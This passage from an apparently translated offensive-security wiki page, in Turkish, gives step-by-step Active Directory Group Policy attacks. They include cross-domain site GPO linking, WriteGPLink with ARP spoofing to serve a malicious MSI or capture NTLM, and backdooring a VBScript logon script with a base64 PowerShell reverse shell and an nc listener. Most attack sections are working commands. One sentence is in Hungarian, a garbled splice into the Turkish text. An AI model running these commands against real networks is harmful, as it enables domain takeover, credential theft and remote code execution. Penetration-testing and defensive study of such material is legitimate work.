### <span class="translation-source-anchor" id="cross-domain-site-gpo-linking-from-a-child-dc"></span>Alt etki alanından siteler arası GPO bağlantısı

AD site nesneleri, bir etki alanı OU’sunda değil, orman genelindeki Configuration adlandırma bağlamında bulunur. **Yazılabilir bir alt etki alanı DC’sinde SYSTEM** denetimine sahipseniz, bu DC’nin yerel Configuration çoğaltması üzerinden bir sitenin `gPLink` değerine yazabilirsiniz. Böylece alt etki alanında barındırılan bir GPO, kök etki alanı DC’si de dahil olmak üzere, söz konusu siteye bağlı diğer etki alanlarındaki bilgisayarlara ulaşabilir. Bu işlem, SID’lerin güven ilişkisi üzerinden enjekte edilmesine bağlı değildir. Sitede yetki devredilmiş bir `WriteGPLink` ACE’sine sahip olmaktan farklıdır: yalnızca alt etki alanı yöneticisinin belirteci gerekli güvenlik bağlamını sağlamaz.<sup>[[19]](#references)[[20]](#references)</sup>

Hedef DC’nin sitesini `Get-ADDomainController -Filter * -Server root.example | Select-Object HostName,Site` ile belirleyin.<sup>[[23]](#references)</sup> Alt etki alanında, **bilgisayar tarafında** çalışan bir eylem içeren bir GPO hazırlayın; örneğin [yukarıda](#abuse-gpo---new-gpoimmediatetask) açıklanan Immediate Task. GroupPolicyBackdoor, bilgisayar adı filtresi içeren bir görev enjekte ederek sitedeki hangi ana bilgisayarların görevi çalıştıracağını sınırlar.<sup>[[20]](#references)[[22]](#references)</sup> Hedef bilgisayarın alt etki alanı GPO’su üzerinde **Okuma** ve **Grup İlkesini Uygula** izinlerine sahip olduğunu ve GPC/GPT’ye LDAP ve SMB üzerinden erişebildiğini doğrulayın.<sup>[[20]](#references)[[24]](#references)</sup>

Alt DC’de **SYSTEM olarak çalışan** bir kabukta, `-Server` ile `New-GPLink` komutunu aynı DC’yi hedefleyecek şekilde çalıştırın. Bu geçersiz kılma olmadan cmdlet başka bir DC’ye bağlanabilir; bu durumda alt DC’nin yerel SYSTEM SID’si siteye yazma yetkisi sağlamaz. Cmdlet’in GPO’yu alt etki alanında çözümlemesi için `-Domain` belirtin.<sup>[[19]](#references)[[21]](#references)</sup>

```powershell
$siteDN = 'CN=Default-First-Site-Name,CN=Sites,CN=Configuration,DC=root,DC=example'
New-GPLink -Name 'Controlled-Child-GPO' -Target $siteDN -Domain child.root.example -Server child-dc.child.root.example
Get-ADObject -Identity $siteDN -Server child-dc.child.root.example -Properties gPLink | Select-Object -ExpandProperty gPLink
```

Configuration bölümü çoğaltmasının ve ilke yenilemesinin tamamlanmasını bekleyin; ardından yalnızca `gPLink` değerini değil, **hedef DC’de oluşan ilkeyi** doğrulayın. A célútvonal meghiúsul, ha a cél nem fér hozzá a gyermekdomén GPO-jához, vagy a rendszer kiszűri. A bizalmi határ kontextusáról lásd: [erdőszintű jogosultságkiterjesztés](../#exploit-writeable-configuration-nc).<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="writegplink--unc-path-hijacking-arp-spoofing"></span>WriteGPLink + UNC yolu ele geçirme (ARP sahteciliği)

Bir OU/etki alanı üzerindeki `WriteGPLink`, GPO'nun kendisini düzenlemeden hedef kapsayıcının `gPLink` özniteliğini değiştirmenize ve **mevcut bir GPO'nun uygulanmasını zorlamanıza** olanak tanır. Bağlantılı GPO, **UNC yolları** (`\\HOST\share\...`) üzerinden uzak içeriğe zaten başvuruyorsa bu yöntem ilgi çekici hâle gelir; çünkü kimliği doğrulanmış kullanıcılar **SYSVOL** 'ü okuyabilir ve çevrimdışı olarak yeniden kullanılabilir ilkeleri arayabilir.<sup>[[11]](#references)</sup>

Üst düzey iş akışı:

1. Bir OU üzerinde `WriteGPLink` iznine sahip bir sorumluyu belirlemek ve bu OU içindeki bilgisayarları/kullanıcıları listelemek için BloodHound'u kullanın.
2. `SYSVOL`'ü salt okunur olarak kopyalayın ve UNC yollarına başvuran **Yazılım Yükleme**, **sürücü eşlemeleri** (`Drives.xml`) ve **oturum açma/başlangıç betikleri** için GPO'ları ayrıştırın.
3. L2 sahteciliğiyle yönlendirmesi daha kolay olduğundan, DFS/etki alanı ad alanı yolları yerine **doğrudan ana bilgisayar adına** başvuran ilkeleri tercih edin (örneğin `\\DC02\share\pkg.msi`).
4. Kurbanın önceden var olan bu ilkeyi işlemesi için seçilen GPO GUID'sini hedef OU'nun `gPLink` değerine ekleyin.
5. Aynı yayın etki alanında UNC ana bilgisayarına ARP sahteciliği uygulayın ve IP adresini yerel olarak bağlayın (`ip addr add <target_ip>/32 dev <iface>`); böylece kurbanın SMB trafiği sizin ana bilgisayarınıza ulaşır.
6. Beklenen yolu/dosya adını bir saldırgan SMB sunucusundan (örneğin `smbserver.py`) sunun ve normal ilke işlemesinin gerçekleşmesini bekleyin.

Örnek `SYSVOL` toplama ve GPO ilişkilendirmesi:

```bash
mkdir -p /mnt/$DOMAIN/SYSVOL/
mount -t cifs -o username=$USER,password=$PASS,domain=$DOMAIN,ro "//$DC_IP/SYSVOL" "/mnt/$DOMAIN/SYSVOL/"
rsync -av --exclude="PolicyDefinitions" --update /mnt/$DOMAIN/SYSVOL .
python3 parse_sysvol.py software -s <SYSVOL> -b <BloodHound_Folder>
python3 parse_sysvol.py drives -s <SYSVOL> -b <BloodHound_Folder>
python3 parse_sysvol.py scripts -s <SYSVOL> -b <BloodHound_Folder>
```

Mevcut GPO'yu hedef OU'ya bağlayın:

```bash
python3 link_gpo.py -u <user> -p '<pass>' -d <domain> -dc-ip <dc_ip> \
  --gpo-guid '{<gpo-guid>}' --target-ou "OU=<TargetOU>,DC=<domain>,DC=<tld>"
```

#### <span class="translation-source-anchor" id="software-installation-unc-hijack---system"></span>Yazılım Yükleme UNC yolunu ele geçirme -> SYSTEM

Bağlantılı GPO, bir UNC yolundaki MSI dosyasını dağıtıyorsa istemci dosyayı **bilgisayar başlatılırken** alır ve **`NT AUTHORITY\SYSTEM`** olarak yükler. Başvurulan ana bilgisayarı taklit edip **aynı paylaşım/yol/ad** altında kötü amaçlı bir MSI sunarak, `WriteGPLink` ayrıcalığını **SYSVOL'u değiştirmeden** SYSTEM bağlamında kod yürütmeye dönüştürebilirsiniz.

Önemli kısıtlamalar:

- **Zamanlama önemlidir**: yeni bağlantı ilke yenilemesinde görülür (genellikle ~90 dakika sonra), ancak **Yazılım Yükleme** genellikle **yeniden başlatma** sırasında tetiklenir.
- Windows Installer, dağıtımı genellikle paketin **`ProductCode`** değeriyle izler. Ürün zaten yüklüyse dağıtım atlanabilir.
- Yükleyicinin paketi reddetmesini önlemek için, sahte MSI dosyasını yamalayarak **`ProductCode`** ve **`PackageCode`** değerlerini GPO'nun beklediği meşru pakettekilerle eşleştirin.
- Eski `.aas` duyuru dosyaları `SYSVOL` içinde kalmış olabilir; bu nedenle dosyaya güvenmeden önce dağıtımın hâlâ etkin göründüğünü doğrulayın.

```bash
ip addr add <unc_host_ip>/32 dev <iface>
arpspoof-ng -i <iface> -t <victim1>,<victim2> -s <unc_host_ip>
smbserver.py <share> ./payloads -smb2support --interface-address <unc_host_ip> -debug -ts
```

#### <span class="translation-source-anchor" id="drive-map-unc-hijack---ntlm-capture--webdav-relay"></span>Sürücü eşlemesi UNC ele geçirme -> NTLM yakalama / WebDAV aktarımı

`Drives.xml` içindeki GPP sürücü eşlemeleri, kullanıcıların oturum açarken veya yeniden bağlanırken yapılandırılmış UNC yolunda kimlik doğrulaması yapmasına neden olur. Başvurulan ana bilgisayarı taklit ederseniz **NetNTLMv2** yakalayabilirsiniz. SMB'nin kasıtlı olarak başarısız olması sağlanırsa Windows, **WebDAV** üzerinden yeniden deneyerek **HTTP üzerinden NTLM** gönderebilir; bu da **LDAP(S)**, **AD CS** veya **SMB**'ye aktarım için çok daha fazla esneklik sağlar.

#### <span class="translation-source-anchor" id="logonstartup-script-unc-hijack"></span>Oturum açma/başlangıç betiği UNC ele geçirme

Aynı yöntem `SYSVOL` içinde bulunan UNC barındırmalı betikler için de geçerlidir:

- **Oturum açma betikleri** genellikle **kullanıcı** bağlamında çalışır.
- **Başlangıç betikleri** genellikle **bilgisayar / SYSTEM** bağlamında çalışır.

Betik yolu taklit edilebilir bir ana bilgisayar adına işaret ediyorsa UNC ana bilgisayarını yönlendirip beklenen konumdan yedek betik içeriği sunun.

## <span class="translation-source-anchor" id="sysvolnetlogon-logon-script-poisoning"></span>SYSVOL/NETLOGON Oturum Açma Betiği Zehirleme

`\\<dc>\SYSVOL\<domain>\scripts\` veya `\\<dc>\NETLOGON\` altındaki yazılabilir yollar, GPO aracılığıyla kullanıcı oturumu açılırken yürütülen oturum açma betiklerinin değiştirilmesine olanak tanır. Bu, oturum açan kullanıcıların güvenlik bağlamında kod yürütülmesini sağlar.

### <span class="translation-source-anchor" id="locate-logon-scripts"></span>Oturum açma betiklerini bulma
- Yapılandırılmış bir oturum açma betiği olup olmadığını görmek için kullanıcı özniteliklerini inceleyin:

```powershell
Get-DomainUser -Identity <user> -Properties scriptPath, scriptpath
```

- Kısayolları veya betik başvurularını bulmak için etki alanı paylaşımlarını tarayın:

```bash
# NetExec spider (authenticated)
netexec smb <dc_fqdn> -u <user> -p <pass> -M spider_plus
```

- Hedefleri SYSVOL/NETLOGON içindeki konumlara işaret eden `.lnk` dosyalarını ayrıştırın (yararlı bir DFIR numarasıdır; GPO'ya doğrudan erişimi olmayan saldırganlar için de işe yarar):

```bash
# LnkParse3
lnkparse login.vbs.lnk
# Example target revealed:
# C:\Windows\SYSVOL\sysvol\<domain>\scripts\login.vbs
```

- BloodHound, mevcut olduğunda kullanıcı nesnesinin oturum açma betiği özniteliği olan `scriptPath`'i gösterir. GPO ile yapılandırılan oturum açma betikleri ayrı bir ilke başvurusudur; bu nedenle geçerli GPO'yu da inceleyin.

### <span class="translation-source-anchor" id="validate-write-access-dont-trust-share-listings"></span>Yazma erişimini doğrulayın (paylaşım listelemelerine güvenmeyin)
Otomatik araçlar, dosyanın tam NTFS ACL’si farklı olsa bile SYSVOL/NETLOGON’u salt okunur olarak gösterebilir. Önce söz konusu dosyayı ve üst dizinini salt okunur biçimde inceleyin; eşleşen Allow ACE’leri hâlâ olası adaylardır, çünkü SMB ve NTFS için etkin erişim, Deny ACE’leri ve geçerli belirteç de önemlidir:

```powershell
Get-Acl -LiteralPath '\\dc.example.test\SYSVOL\example.test\scripts\login.vbs' |
  Format-List Owner,AccessToString
Get-Acl -LiteralPath '\\dc.example.test\SYSVOL\example.test\scripts' |
  Format-List Owner,AccessToString
```

Yetkili bir yazma testi hedefe özel ve geri alınabilir olmalı; özgün betek yedeklenip geri yüklenmelidir. Erişimi sınamak için çalışan bir oturum açma betiğinin üzerine yazmayın; başarılı bir yazma işlemi, sonraki kullanıcının oturum açışında çalışabilir.

### <span class="translation-source-anchor" id="poison-a-vbscript-logon-script-for-rce"></span>RCE için VBScript oturum açma betiğine kötü amaçlı kod ekleme
Ters kabuk başlatan bir PowerShell komutu ekleyin (revshells.com’dan oluşturun) ve işlevselliği bozmamak için özgün mantığı koruyun:

```vb
' At top of login.vbs
Set cmdshell = CreateObject("Wscript.Shell")
cmdshell.run "powershell -e <BASE64_PAYLOAD>"

' Existing mappings remain
MapNetworkShare "\\\\<dc_fqdn>\\apps", "V"
MapNetworkShare "\\\\<dc_fqdn>\\docs", "L"
```

Ana makinenizde dinleyiciyi başlatın ve bir sonraki etkileşimli oturum açmayı bekleyin:

```bash
rlwrap -cAr nc -lnvp 443
```

Notes:
- Yürütme, oturum açan kullanıcının belirteciyle gerçekleşir (SYSTEM olarak değil). Kapsam, bu betiği uygulayan GPO bağlantısıdır (OU, site, etki alanı).
- Kullanımın ardından özgün içeriği ve zaman damgalarını geri yükleyerek temizleyin.


## <span class="translation-source-anchor" id="references"></span>Kaynaklar

- [1] [Active Directory ACL/ACE’lerini kötüye kullanma](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces)
- [2] [Ayrıcalıklı hesaplar ve belirteç ayrıcalıkları](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)
- [3] [BloodHound 1.3 – ACL saldırı yolu güncellemesi](https://wald0.com/?p=112)
- [4] [ActiveDirectoryRights Numaralandırması - Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectoryrights?view=netframework-4.7.2)
- [5] [Active Directory’de ACL’lerle ayrıcalık yükseltme](https://blog.fox-it.com/2018/04/26/escalating-privileges-with-acls-in-active-directory/)
- [6] [Active Directory ayrıcalıklarını ve ayrıcalıklı hesapları tarama](https://adsecurity.org/?p=3658)
- [7] [ActiveDirectoryAccessRule Oluşturucusu - Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectoryaccessrule.-ctor?view=netframework-4.7.2#System_DirectoryServices_ActiveDirectoryAccessRule__ctor_System_Security_Principal_IdentityReference_System_DirectoryServices_ActiveDirectoryRights_System_Security_AccessControl_AccessControlType_)
- [8] [BloodyAD – Linux’tan AD özniteliği/UAC işlemleri](https://github.com/CravateRouge/bloodyAD)
- [9] [Samba – net rpc (grup üyeliği)](https://www.samba.org/)
- [10] [HTB Puppy: AD ACL’lerini kötüye kullanma, KeePassXC Argon2 parolasını kırma ve DPAPI şifre çözme ile DC yöneticiliğine yükselme](https://0xdf.gitlab.io/2025/09/27/htb-puppy.html)
- [11] [TrustedSec - ARP Around and Find Out: Kod yürütme ve NTLM aktarımı için GPO UNC yollarını ele geçirme](https://trustedsec.com/blog/arp-around-and-find-out-hijacking-gpo-unc-paths-for-code-execution-and-ntlm-relay)
- [12] [GPOddity: NTLM aktarımı ve diğer yöntemlerle Active Directory GPO’larını istismar etme](https://www.synacktiv.com/publications/gpoddity-exploiting-active-directory-gpos-through-ntlm-relaying-and-more)
- [13] [OU şakası mı? - Petros Koutroumpis](https://labs.withsecure.com/publications/ou-having-a-laugh)
- [14] [OUned.py: Active Directory’de gizli Kuruluş Birimlerinin ACL saldırı vektörlerini istismar etme](https://www.synacktiv.com/publications/ounedpy-exploiting-hidden-organizational-units-acl-attack-vectors-in-active-directory)
- [15] [Ağda meşru Active Directory hizmetlerini taklit etme: GPO istismarı örneği](https://synacktiv.com/en/publications/simulating-legitimate-active-directory-services-on-the-network-the-case-of-gpo.html)
- [16] [Synacktiv GPOddity](https://github.com/synacktiv/GPOddity)
- [17] [Synacktiv OUned](https://github.com/synacktiv/OUned)
- [18] [HTB: Hercules — OU taşıma ve devralınan ACL’lerin kötüye kullanımı](https://0xdf.gitlab.io/2026/09/21/htb-hercules.html)
- [19] [SID filtresi etki alanları arasında güvenlik sınırı olarak mı? (Bölüm 4) - Sitede GPO saldırısı](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [20] [Görünmeyen Site: Active Directory Sitelerini Listeleme ve Saldırma](https://www.synacktiv.com/en/publications/site-unseen-enumerating-and-attacking-active-directory-sites)
- [21] [New-GPLink - Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/grouppolicy/new-gplink?view=windowsserver2025-ps)
- [22] [GroupPolicyBackdoor](https://github.com/synacktiv/GroupPolicyBackdoor)
- [23] [Get-ADDomainController - Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/activedirectory/get-addomaincontroller?view=windowsserver2025-ps)
- [24] [Windows'ta Grup İlkesi kapsamı - Microsoft Learn](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/group-policy/group-policy-scope)
{{#include ../../../banners/hacktricks-training.md}}
